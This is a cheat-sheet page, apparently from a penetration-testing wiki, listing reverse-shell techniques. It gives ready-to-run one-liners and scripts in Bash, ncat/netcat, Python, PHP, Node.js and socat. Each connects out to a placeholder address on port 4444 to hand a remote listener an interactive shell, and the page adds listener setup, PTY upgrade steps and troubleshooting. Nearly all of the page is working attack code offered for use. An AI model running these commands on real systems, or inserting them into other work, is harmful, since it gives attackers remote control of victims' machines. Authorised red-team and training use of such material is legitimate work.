---
title: Reverse Shells
description: >-
  Outbound shell connections with matched listeners, runtime requirements, and terminal handling for Unix and Windows.
icon: route
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Reverse Shells

## Reverse Shells — Cheat Sheet

{% hint style="info" %}
**What is a Reverse Shell?**

A reverse shell starts an outbound connection from a host and carries a command interpreter over that connection. The receiving listener must use the same transport and port. A plain socket usually provides a byte stream, not a full terminal with job control.
{% endhint %}

Use the listener commands on the receiving machine and the connection commands on the connecting host. Replace `192.0.2.10` with the receiver's reachable address; port `4444` must be reachable through the network and host firewall. These examples require an available local interpreter or executable; they do not create an initial execution primitive.

<details open>

<summary>Listener Setup</summary>

{% code title="Receive a plain TCP connection with Ncat" overflow="wrap" %}
```bash
ncat -l -v 4444
```
{% endcode %}

{% code title="Receive a plain TCP connection with netcat" overflow="wrap" %}
```bash
nc -lvnp 4444
```
{% endcode %}

Netcat options differ between implementations. The second example uses the common OpenBSD/traditional syntax; prefer Ncat when consistent options across platforms matter.

{% code title="Receive a TLS connection with Ncat" overflow="wrap" %}
```bash
ncat --ssl -l -v 4444
```
{% endcode %}

Pair this listener only with a TLS client. Without explicit certificate files, Ncat creates a temporary certificate. `--ssl` alone encrypts the connection but does not authenticate the server; verification requires `--ssl-verify` and an appropriate trust configuration.

</details>

<details open>

<summary>Bash Connections</summary>

{% code title="Interactive Bash over a TCP redirection" overflow="wrap" %}
```bash
bash -c 'bash -i >& /dev/tcp/192.0.2.10/4444 0>&1'
```
{% endcode %}

{% code title="Connect through an explicit file descriptor" overflow="wrap" %}
```bash
bash -c 'exec 3<>/dev/tcp/192.0.2.10/4444; /bin/sh <&3 >&3 2>&3'
```
{% endcode %}

`/dev/tcp` is a Bash redirection feature, not a normal filesystem device. These commands require a Bash build with network redirections; running them directly under `sh` or `dash` is not equivalent.

</details>

<details open>

<summary>Ncat and Netcat Connections</summary>

{% code title="Attach a Unix shell with Ncat" overflow="wrap" %}
```bash
ncat 192.0.2.10 4444 --sh-exec '/bin/sh -i 2>&1'
```
{% endcode %}

{% code title="Attach a Windows command prompt with Ncat" overflow="wrap" %}
```powershell
ncat.exe 192.0.2.10 4444 --exec cmd.exe
```
{% endcode %}

{% code title="Connect a Unix shell to the TLS listener" overflow="wrap" %}
```bash
ncat --ssl 192.0.2.10 4444 --sh-exec '/bin/sh -i 2>&1'
```
{% endcode %}

{% code title="Traditional netcat with executable support" overflow="wrap" %}
```bash
nc -e /bin/sh 192.0.2.10 4444
```
{% endcode %}

`nc -e` requires an implementation that exposes executable support; OpenBSD netcat does not. Ncat's `--exec` and `--sh-exec` are separate, explicitly supported options.

{% code title="Use a private FIFO when netcat lacks executable support" overflow="wrap" %}
```bash
shell_dir=$(mktemp -d) || exit 1
mkfifo "$shell_dir/io" || exit 1
cat "$shell_dir/io" | /bin/sh -i 2>&1 | nc 192.0.2.10 4444 > "$shell_dir/io"
```
{% endcode %}

This creates a new temporary directory rather than overwriting a shared FIFO path. After the pipeline stops, the directory and FIFO remain available for explicit cleanup.

</details>

<details open>

<summary>Scripting Runtimes</summary>

{% code title="Python socket with a shell subprocess" overflow="wrap" %}
```bash
python3 -c 'import os,socket,subprocess; s=socket.create_connection(("192.0.2.10",4444)); [os.dup2(s.fileno(),fd) for fd in (0,1,2)]; subprocess.call(["/bin/sh","-i"])'
```
{% endcode %}

{% code title="Python socket with a Unix pseudo-terminal" overflow="wrap" %}
```python
import os
import pty
import socket

with socket.create_connection(("192.0.2.10", 4444)) as connection:
    for descriptor in (0, 1, 2):
        os.dup2(connection.fileno(), descriptor)
    pty.spawn(["/bin/bash", "-i"])
```
{% endcode %}

Both Python examples require Unix-style file descriptors and a local shell. The second allocates a PTY on the connecting host; the receiving terminal still needs suitable local settings for a fully interactive session.

{% code title="PHP shell using actual socket descriptors" overflow="wrap" %}
```bash
php -r '$s=stream_socket_client("tcp://192.0.2.10:4444",$errno,$errstr,10); if (!$s) { exit(1); } $p=proc_open("/bin/sh -i",[0=>$s,1=>$s,2=>$s],$pipes); if (is_resource($p)) { proc_close($p); } fclose($s);'
```
{% endcode %}

This requires PHP CLI, a Unix shell, and an enabled `proc_open` function. It passes the socket resource directly rather than assuming that its operating-system descriptor is `3`.

{% code title="Node.js stream connection to a Unix shell" overflow="wrap" %}
```javascript
const net = require('node:net');
const { spawn } = require('node:child_process');
const connection = net.createConnection({ host: '192.0.2.10', port: 4444 });
let shell;
connection.on('connect', () => {
  shell = spawn('/bin/sh', ['-i']);
  connection.pipe(shell.stdin);
  shell.stdout.pipe(connection);
  shell.stderr.pipe(connection);
  shell.on('error', () => connection.destroy());
  shell.on('close', () => connection.end());
});
connection.on('error', () => connection.destroy());
connection.on('close', () => { if (shell) shell.kill(); });
```
{% endcode %}

Run this as a CommonJS script, for example `node reverse.cjs`. It requires Node.js and `/bin/sh`; it provides stream I/O rather than a PTY.

</details>

<details open>

<summary>Socat and Terminal Handling</summary>

{% code title="Plain TCP listener with standard input and output" overflow="wrap" %}
```bash
socat TCP-LISTEN:4444,reuseaddr STDIO
```
{% endcode %}

{% code title="Interactive terminal listener" overflow="wrap" %}
```bash
socat FILE:"$(tty)",raw,echo=0 TCP-LISTEN:4444,reuseaddr
```
{% endcode %}

{% code title="Connect Bash through a pseudo-terminal" overflow="wrap" %}
```bash
socat TCP:192.0.2.10:4444 EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane
```
{% endcode %}

Use the interactive listener from a real Unix terminal, not a background job or non-interactive pipe. The connection example requires Socat and Bash on the connecting host. If interrupted raw-mode handling leaves the receiving terminal unusable, type `reset` or run `stty sane` from that terminal.

{% code title="Allocate a PTY inside an existing Unix shell" overflow="wrap" %}
```bash
python3 -c 'import pty; pty.spawn(["/bin/bash","-i"])'
```
{% endcode %}

This upgrades only the remote side of an existing session. Local echo, terminal dimensions, and signal forwarding are separate concerns; a PTY does not add transport encryption.

</details>

<details open>

<summary>Connection Troubleshooting</summary>

{% code title="Check whether the receiver is reachable" overflow="wrap" %}
```bash
nc -vz 192.0.2.10 4444
```
{% endcode %}

A connectivity probe can consume a one-shot listener. Restart that listener before opening the actual shell connection.

{% code title="Inspect the listening socket on Linux" overflow="wrap" %}
```bash
ss -ltnp 'sport = :4444'
```
{% endcode %}

If no connection arrives, check the receiver address, listener bind address, routing, NAT, and outbound firewall rules. If a connection opens but the shell fails, check executable paths, runtime availability, and whether the client and listener both use plain TCP or both use TLS.

</details>
